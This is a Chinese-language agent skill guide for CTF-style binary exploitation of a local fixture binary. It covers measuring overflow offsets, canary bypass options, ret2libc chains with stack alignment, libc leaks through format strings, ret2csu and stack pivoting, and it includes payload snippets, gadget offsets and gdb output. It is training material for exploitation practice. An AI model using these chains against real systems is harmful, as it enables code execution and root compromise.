---
name: pwn-stack-rop-ret2libc
title: "栈溢出到 ret2libc / ret2csu / 栈迁移"
category: binary-pwn
stages: [exploitation, verification]
triggers: [stack-overflow, cyclic, canary, ret2libc, ret2csu, pivot, rop, movaps, offset]
summary: "偏移只认 cyclic -l 实测（源码 char[64] 实测常是 88 不是 72）；崩在 ret 上说明踩的是 saved rbp；ret2libc 要 saved rbp 写回、要对齐补 ret、要用 ldd 验过的 libc 算偏移，三件缺一件就只回显不给 shell。"
offline_ready: true
author: 4nubisr00t
license: Apache-2.0
version: "1.0.0"
os_support: [wsl, linux, windows]
requires_bins: [python3, gdb, objdump, ROPgadget, one_gadget, readelf]
required_mcp_tools: [re-mcp, ghidra-reva-mcp, kali-mcp, gdb, canvas_upsert_node, canvas_group_nodes]
examples:
  - "fixture vuln：option 5 的 read(0, rbp-0x50, 0x200)，cyclic 200 灌入后 SIGSEGV at 0x401534（ret 指令），rbp=0x6161617661616175、[rsp]=0x6161617861616177，cyclic -l 得 88（rbp 偏移 80）；源码看着像 72+8，实测 88。"
  - "同一题 ret2libc：%9$s 读 puts@got=0x403fb8 得 2.43-8 的 puts=0x730faf459d60 → base=0x730faf3d8000（页对齐自检通过），链 [ret, pop rdi, /bin/sh, system] = 120 字节，回显 PWNED_42 / uid=0(root)。"
  - "去掉链首那个 ret gadget 后同一份 payload 崩在 do_system+101 movaps %xmm1,(%rsp)，rsp=0x7ffe987a7ec8（低半字节 8）——16 字节对齐不是玄学，是这条指令的硬要求。"
---

# 栈溢出到 ret2libc / ret2csu / 栈迁移 (`pwn-stack-rop-ret2libc`)

> 一句话：**先量出"离返回地址多远"，再决定"返回到哪"。偏移错了后面全是白工；偏移对了但 saved rbp / 栈对齐 / libc 身份错一个，症状都是"能回显、不给 shell"。**

## 0. 判据表：现在能不能写链

| 手上的状态 | 能否往下走 | 缺的那一件 |
| --- | --- | --- |
| 反编译看到 `read(0, buf, 0x200)`，`buf` 是 `char[64]` | ✗ | `cyclic -l` 实测偏移（帧大小 ≠ 偏移） |
| 有偏移但没看 `$pc` 是 pattern 还是停在 `ret` | ✗ | 一次带 `x/8gx $rsp` 的崩点快照 |
| 崩在 `ret` 指令上，`[rsp]` 是 pattern | ✓（这是正常形态） | — |
| 有偏移、有 gadget，但没确认 saved rbp 写回 | ✗ | 退出路径上 `mov rbx,[rbp-0x8]` 会先崩 |
| 链里有 `system`，但没算 `(rsp+8*n) % 16` | ✗ | 对齐判定（差 8 就在链首补一个 `ret`） |
| libc 偏移来自"某个博客/某个版本" | ✗ | `sha256` + 版本串对齐后的那份 libc |
| 偏移 + 对齐 + libc 身份 + gadget 齐 | ✓ | — |
| 目标是 `ret2csu`，但没确认 `__libc_csu_init` 还在 | ✗ | `objdump -d ./bin \| grep __libc_csu_init` |

## 1. 偏移：只认 `cyclic -l`（这一节的数字全部来自本机实测）

### 1.1 一次到位的崩点采集

```bash
python3 scripts/helper.py cyclic --len 200 --raw --out pattern.bin     # 与 pwntools 同序
gdb -q -nx -batch -ex 'run < pattern.bin' -ex 'info registers rip rbp rsp' \
    -ex 'x/i $pc' -ex 'x/8gx $rsp' ./vuln
```

夹具 `vuln` 的实测回显（option 5 = `read(0, rbp-0x50, 0x200)`）：

```
Program received signal SIGSEGV, Segmentation fault.
0x0000000000401534 in main ()
rip            0x401534            0x401534 <main+904>
rbp            0x6161617661616175  0x6161617661616175
rsp            0x7fffffffdf38      0x7fffffffdf38
=> 0x401534 <main+904>:	ret
   0x401535:	add    %al,(%rax)
0x7fffffffdf38:	0x6161617861616177	0x6261617a61616179
$1 = 0x6161617861616177
```

判读三件：

1. `$pc` **没有**变成 pattern，它停在 `0x401534 <main+904>: ret` 上——这说明覆盖到的不是返回地址，而是 **saved rbp**：`leave`（`mov rsp,rbp; pop rbp`）把坏 rbp 灌进 `rsp`，紧接着 `ret` 从那个非法栈地址取指令地址 → `#GP`，`$pc` 留在 `ret` 不动。
2. `rbp = 0x6161617661616175` → 反查是 pattern[80:88] = `uaaavaaa` → **offset_rbp = 80**。
3. `[rsp] = 0x6161617861616177` → pattern[88:96] = `waaaxaaa` → **offset_ret = 88**。

```bash
$ python3 scripts/helper.py offset --value 0x6161617861616177 --width 8
value  : 77 61 61 61 78 61 61 61
offset : 88   (width=8, little, source=de Bruijn B(26,4))
```

**源码看着像 72，实测 88**：`sub rsp,0x58`（0x58 = 88）里，`buf` 在 `rbp-0x50`，中间还夹着 `push rbx` 存下来的 `rbx`（`[rbp-0x8]`）。凡是"`char[64]` + 8 = 72"这种算法，在这类编译产物上必错 16。

### 1.2 pwntools `cyclic_find` 的截断坑

`cyclic_find(0x6161617861616177)` 会先抱怨再截断：

```
[!] cyclic_find() expected an integer argument <= 0xffffffff, you gave 0x6161617861616177
    Unless you specified cyclic(..., n=8), you probably just want the first 4 bytes.
    Truncating the data at 4 bytes.
88
```

结论对（88），但**过程是"低 4 字节"口径**。当崩溃值来自 8 字节泄漏（例如 `%s` 读到的指针）时，必须用 `cyclic_find(..., n=8)` 或 `helper.py offset --width 8`；`--scan` 则是在 8 字节里找**第一个完整的 4 字节窗口**，用于"我只有一个可能被截断的 8 字节读数"的场合：

```bash
$ python3 scripts/helper.py offset --value 0x00616161786161 --scan
window 61 61 78 61  at +0 → offset 90
```

### 1.3 `0xdeadbeef` 与 `0xdeadbeefdeadbeef` 的区别（决定崩点形状）

| 返回值样例 | 是否规范地址 | 现象 | 用途 |
| --- | --- | --- | --- |
| `0xdeadbeef` | 是（零扩展成 `0x00000000deadbeef`） | `$pc` 直接变成 `0xdeadbeef`，`rip` 好 grep | 最小 PoC 的崩点标记，固定值便于"三次一致"判定 |
| `0xdeadbeefdeadbeef` | 否（bit47 与 bit63 不一致） | 触发 #GP，`$pc` **不变**，只看到 `SIGSEGV` | 只用于"确认能覆盖到返回地址"，不能拿来定位偏移 |
| `0x6161617861616177`（pattern 8 字节） | 否 | 同上，`$pc` 不动，看 `[rsp]` | cyclic 取证 |

所以最小 PoC 一律用 `0xdeadbeef`（零扩展），不要用重复 4 字节凑出来的 8 字节值。

## 2. Canary 的三条路（有 canary 时先选路，再动手）

| 路线 | 前提 | 具体做法 | 代价 |
| --- | --- | --- | --- |
| 泄露 | 程序有回显（`printf(buf)` / `puts` 到可控指针 / `write`） | 把 canary 所在栈槽读出来（fmt 的 `%N$p`，或 `write(1, buf+N, 8)`） | 需要一次额外交互；偏移要重测 |
| 单字节爆破 | 服务是 `fork` 模型（父进程 fork，子进程处理） | 逐字节猜，崩了重连，每字节 ≤ 256 次；末字节固定 `0x00` | 交互量大，需要稳定连接；`b"\\x00"` 不能出现在 payload 中间 |
| 改走堆 | 有 `malloc/free` 且存在 UAF/溢出 | 不碰栈，直接打 tcache/fastbin/FSOP | 需要堆原语（转 `pwn-heap-*`） |

夹具 `vuln` **没有** canary（`dynsym` 无 `__stack_chk_fail`），所以本文的演练直接覆盖返回地址；`vuln_canary` 才需要上面三条之一。

## 3. ret2libc：三件必须做对的事

### 3.1 saved rbp 要写回合法值（否则崩在 `leave` 之前）

夹具的退出路径：

```
  40152f:	48 8b 5d f8          	mov    rbx,QWORD PTR [rbp-0x8]
  401533:	c9                   	leave
  401534:	c3                   	ret
```

`saved rbp` 被踩成 `0x4141414141414141` 时，第一句 `mov rbx,[rbp-0x8]` 就去解引用非法地址，**根本到不了 `ret`**。本机第一版 exp 的症状就是"回显正常、没有 shell、进程直接死"。

修法：先用 `%1$p` 拿到 `buf` 地址（实测 `%1$p` = `buf` 本身），把 `buf + 0x50` 写回 saved rbp 槽：

```python
payload = flat([b"A" * 0x50, p64(buf_addr + 0x50), *map(p64, chain)])
```

### 3.2 16 字节对齐：`system` 里的 `movaps` 是硬要求

未补 `ret` 的链在 gdb 里的真实崩点：

```
Program received signal SIGSEGV, Segmentation fault.
0x00007c12b80cdd65 in do_system (line=0x7c12b82251b2 "/bin/sh") at ../sysdeps/posix/system.c:117
=> 0x7c12b80cdd65 <do_system+101>:	movaps %xmm1,(%rsp)
rip            0x7c12b80cdd65
rsp            0x7ffe987a7ec8          # 低半字节 8 → 16 字节不对齐
#0  0x00007c12b80cdd65 in do_system (line=0x7c12b82251b2 "/bin/sh")
```

判据：**走进目标函数时 `rsp % 16` 必须等于 8**（等价于"刚被 `call` 压过返回地址"）。用 `helper.py align-check` 算：

```bash
$ python3 scripts/helper.py align-check --rsp 0x7ffca6a6b668 --pops 3
rsp        : 0x7ffca6a6b668  (mod16 = 0x8)
qwords     : 3（不含额外 ret）
entry mod16: 0x0   aligned=False
advice     : 不对齐：在链首多塞一个 ret gadget（+8 字节），否则 system 内部 movaps … 会 SIGSEGV
```

`--pops` = 从 `ret` 指令处的 `[rsp]` 起，到跳进目标函数为止被弹掉的 qword 数（含每一跳的 `ret`）。
链 `[pop_rdi, binsh, system]` 是 3；链首再垫一个 `ret` 就是 4。夹具上的实测结论：**3 崩、4 成**。

### 3.3 libc 身份必须与运行时同源

`%9$s` 读 `puts@got`（`0x403fb8`）得到 6 字节 puts 地址，减 `puts_off` 得 base。两个前提：

- 槽位号是这道题实测的：`%8$p` = `buf[0:8]`、`%9$p` = `buf[8:16]`，所以 payload 要写成 `b"%9$sAAAA" + p64(PUTS_GOT)`（格式串占前 8 字节，目标地址落 `buf[8:16]`）。
- `puts_off` 来自**运行时那一份** libc。本机实测：夹具里的 2.42-13 是 `puts=0x82060`，而运行时是 2.43-8、`puts=0x81d60`。用错那一份，`base` 会差 0x300，链跑进 `do_system` 的邻居地址，症状是 `SIGSEGV` 而不是 shell。

自检一行：`assert base & 0xFFF == 0`——base 必须页对齐；对不上就是 libc 身份错了（或锚点取错）。

## 4. ret2csu：gcc ≥ 8 可能已经没有 `__libc_csu_init`

先查，别背模板：

```bash
$ objdump -d ./vuln | grep -c __libc_csu_init
0
```

夹具 `vuln` 就是 0（编译器已经不再生成这个函数），所以**这题上 ret2csu 走不通**。能用的替代：

| 替代 | 需要什么 | 备注 |
| --- | --- | --- |
| libc 里的 `pop rdi; ret` | 一次 libc 泄露 | 本机 2.43-8 = `0x2aaf7`；最常用 |
| `__libc_csu_init` 两段 | gcc < 8 的产物 | 结构：`pop rbx/rbp/r12-r15; ret` + `call [r15+rbx*8]` + `add rsp,8; 六个 pop; ret` |
| `ret2dlresolve` | 无 libc 泄露、`.bss` 可写 | 需要 PLT0 + 可控栈参；32 位更简单 |
| `SROP` | 能控 `rax=15` + `syscall` | 一次 `sigreturn` 拿全寄存器 |

ret2csu 的硬限制：`call [r15+rbx*8]` 前是 `mov edi, r12d`，**第一个参数只有 32 位**，只能传 `.bss`/GOT 这种低地址；要传 libc 高位地址得二次搬运。

## 5. 栈迁移（`leave; ret`）：只写得下"一格 rbp + 一格返回地址"时用

原理两句：`leave` = `mov rsp,rbp; pop rbp`；`ret` 取 `[rsp]`。
所以第一段只写 **8 字节新 rbp** + **`leave; ret`**，就能把 `rsp` 搬到任意可控区（`.bss` / 堆 / 栈上另一处），第二段从那里开始才是真链。

夹具里 `leave; ret` = `0x401533`（实测），`ret` = `0x401534`，`.bss` 从 `0x404040` 起（`notes` 表）。

```python
stage1 = flat([b"A" * 0x50, fake + 0x100, LEAVE_RET])     # 只覆盖 saved rbp + ret
# 再把 fake 区填成 [任意 rbp, pop_rdi, binsh, system]
```

约束：迁移目标地址必须**已知且可写**（非 PIE 的 `.bss` 最省心）；PIE 下要先泄露。

## glibc / 架构差异矩阵（与其它 pwn skill 同口径）

| 版本 | 与本文直接相关的点 | 对链的影响 |
| --- | --- | --- |
| 2.23 | 无 tcache，`__malloc_hook`/`__free_hook` 在 | 无 libc 泄露时也能靠 hook 落点；`system` 偏移与 2.3x 不同 |
| 2.27 | tcache 无 key | `__free_hook = system` 是主力路线 |
| 2.31 | 仍无 safe-linking | 同上 |
| 2.34 | 移除两个 hook | 只能 `system("/bin/sh")` / FSOP / `setcontext` |
| 2.39–2.43（本机 2.43-8） | `system` 内部仍有 `movaps` 对齐硬要求 | 链首补 `ret`；`puts@0x81d60`、`system@0x541b0`、`/bin/sh@0x1ab1b2` |

架构差异：

- **x86-64**：`pop rdi; ret` / `syscall` / `leave; ret`；栈 16 字节对齐，`movaps` 崩点在 `system` 内部。
- **i386**：参数走栈，`int 0x80`；`ret2libc` 链是 `[system, ret_addr, binsh]`，多一个假返回地址槽。
- **AArch64**：`x0-x7` 传参，返回地址在 `x30`；栈溢出覆盖的是 `x29/x30` 一对，gadget 形态 `ldp x29,x30,[sp],#0x10; ret`。
- **ARM32**：`r0-r3` 传参，`pc` 可直接控（`pop {r0,pc}`）；切 Thumb 要把地址置位（`|1`）。

## 上游衔接：怎么用 `handoff.json` 起手

1. 读 `protections`：`canary=false` 才直接覆盖返回地址（夹具即此），否则回到 §2 选路。
2. 读 `imports.dangers`：找 `read/recv` 这类输入源与其 `plt_index`；`plt_index` 为 `"?"` 的项（IRELATIVE）不要用。
3. 读 `protections.relro`：`full` 时别想改 GOT（夹具 `.got` @`0x403f98` 只读），`system` 直跳是主路。
4. 读 `next_actions`：里面通常已写明"先 `cyclic` 实测偏移"。
5. 没有交接包时自补：`cyclic` → `gdb` 看 `$pc`/`[rsp]` → `offset` 反查 → 保护面用 `pwn-env-triage-patch` 的 `triage`。

## 画布记录：利用链落点

```python
canvas_upsert_node(node_id="cap_stack_ovf_88", title="能力：栈溢出 → 可控 RIP @offset 88",
    kind="capability",
    summary="option5 read(0, rbp-0x50, 0x200) 写 512 字节进 80 字节栈帧；buf=rbp-0x50，saved rbp=+80，return addr=+88；无 canary、非 PIE、full RELRO。",
    parent_ids=["sink_read_4014c9"], edge_label="leaks",
    original_name="main", semantic_name="menu_stack_option5", address="0x4014c9",
    extracted_data=[{"label": "offset_ret", "value": "88", "note": "cyclic -l 0x6161617861616177"},
                    {"label": "offset_rbp", "value": "80", "note": "rbp=0x6161617661616175"},
                    {"label": "buf", "value": "rbp-0x50"},
                    {"label": "len_src", "value": "0x200 常量 @0x4014bc"},
                    {"label": "prot", "value": "NX=on PIE=off Canary=off RELRO=full"},
                    {"label": "libc", "value": "2.43-8 puts@0x81d60", "note": "sha256 2c8b2f03…"}],
    evidence_path="artifacts/handoff.json")

canvas_upsert_node(node_id="cap_libc_leak_puts_got", title="能力：puts@got 泄漏 → libc base",
    kind="capability",
    summary="option6 printf(buf)：%9$s 解 buf[8:16]=p64(0x403fb8) 读 6 字节 puts 地址；减 0x81d60 得 base，页对齐自检通过（实测 0x730faf3d8000）。",
    parent_ids=["main_4011ac"], edge_label="leaks",
    extracted_data=[{"label": "slot", "value": "%9$s", "note": "%8=buf[0:8], %9=buf[8:16]"},
                    {"label": "got", "value": "0x403fb8"},
                    {"label": "leak", "value": "0x730faf459d60"},
                    {"label": "base", "value": "0x730faf3d8000"}])

canvas_upsert_node(node_id="act_ret2libc_chain", title="动作：ret2libc（对齐补 ret + saved rbp 还原）",
    kind="action",
    summary="payload = A*0x50 + p64(buf+0x50) + [ret, pop_rdi, binsh, system]，120 字节；回显 PWNED_42 / uid=0(root)。",
    parent_ids=["cap_stack_ovf_88", "cap_libc_leak_puts_got"], edge_label="escalates",
    extracted_data=[{"label": "align", "value": "链首 ret 0x28676", "note": "不补则 do_system+101 movaps 崩"},
                    {"label": "gadgets", "value": "pop rdi 0x2aaf7 / system 0x541b0 / binsh 0x1ab1b2"},
                    {"label": "trigger", "value": "菜单送 7", "note": "别让 scanf 吞掉 shell 命令"}])

canvas_upsert_node(node_id="find_movaps_misalign", title="发现：未对齐时崩在 do_system+101",
    kind="finding",
    summary="movaps %xmm1,(%rsp)，rsp=0x7ffe987a7ec8（低半字节 8）；bt #0 do_system(line='/bin/sh') 证明链已到 system，只差 8 字节。",
    parent_ids=["act_ret2libc_chain"], edge_label="verifies",
    address="0x7c12b80cdd65",
    extracted_data=[{"label": "insn", "value": "movaps %xmm1,(%rsp)"},
                    {"label": "rsp_mod16", "value": "8"}])

canvas_group_nodes(group_id="grp_chain_vuln_ret2libc", title="利用链：vuln → ret2libc",
    summary="栈溢出(88) → puts@got 泄漏 → 对齐补 ret → system('/bin/sh')；卡点已从 movaps 收敛到 saved rbp 还原。",
    member_ids=["cap_stack_ovf_88", "cap_libc_leak_puts_got", "act_ret2libc_chain", "find_movaps_misalign"],
    parent_ids=["bin_vuln_401000"], collapsed_default=True)
```

## 6. 坑点自查（现象 → 根因 → 处置）

| 现象 | 根因 | 处置 |
| --- | --- | --- |
| 崩在 `ret` 指令，`$pc` 没变成 pattern | 覆盖的是 saved rbp，`leave` 把坏 rbp 灌进 `rsp` | 看 `[rsp]` 而不是 `$pc`；`0x50`/`0x58` 分开记 |
| `cyclic -l` 给出的偏移偏小 | pattern 长度不够，落回重复区 | `cyclic` 长度 ≥ 偏移 + 16；本机用 200 |
| `flat()` 报 `does not support values of type <class 'set'>` | 把 payload 写成了集合 `{a, b}` | 用列表 `flat([a, b])` |
| 回显正常但进程直接死、没 shell | saved rbp 被踩坏，退出路径 `mov rbx,[rbp-0x8]` 先崩 | 把 `buf+0x50` 写回 saved rbp 槽 |
| 崩在 `do_system+101` 的 `movaps` | 栈未 16 字节对齐 | 链首补 `ret`；用 `align-check` 算 |
| shell 起来了但命令没反应 | `scanf`/`getline` 把后面那行吞进 stdio 缓冲 | 用"无效菜单项"触发返回，直到 `interactive()` 再发命令 |
| `system` 地址算出来链就跑飞 | libc 与运行时不同源（2.42 vs 2.43 实测差 0x300） | `sha256` + 版本串核对；`base & 0xFFF == 0` 自检 |
| `objdump | grep __libc_csu_init` 是 0 | gcc ≥ 8 不再生成 | 改用 libc gadget / ret2dlresolve / SROP |
| `%9$s` 读出来是 4 字节垃圾 | 格式串前 8 字节被地址占了 | 格式串必须占 `buf[0:8]`，地址放 `buf[8:16]` |

## 7. 验收清单

- [ ] 偏移来自 `cyclic -l`（或 `offset --value … --width 8`），附原始 gdb 回显，**不是** `帧大小+8`
- [ ] saved rbp 偏移与 ret 偏移分别记录（夹具 80 / 88）
- [ ] 最小 PoC 三次运行崩点一致（`$pc` 或 `[rsp]` 同值）
- [ ] 有 canary 时，三条路里选了一条并写明为什么
- [ ] libc 身份三件齐（sha256 / 版本串 / 与 ld 同源），`base` 通过 `& 0xFFF == 0` 自检
- [ ] 对齐判定有数字（`rsp % 16`、`pops`、是否需要额外 `ret`），并有"去掉 ret 就崩在 movaps"的对照
- [ ] saved rbp 已写回合法值，附"不写回时的崩点"证据
- [ ] `ret2csu` 若被选为方案，`objdump -d | grep __libc_csu_init` 非 0，且说明 `edi` 只有 32 位的限制
- [ ] 触发返回的方式不会吞掉后续输入（本机用菜单无效项 `7`）
- [ ] 端到端跑通 ≥3 次，回显里有 `id` 的 `uid=0(root)` 或等价证据
- [ ] 画布 `capability` 用 `leaks`、`action` 用 `escalates`、`finding` 用 `verifies`，`member_ids` 全部真实存在
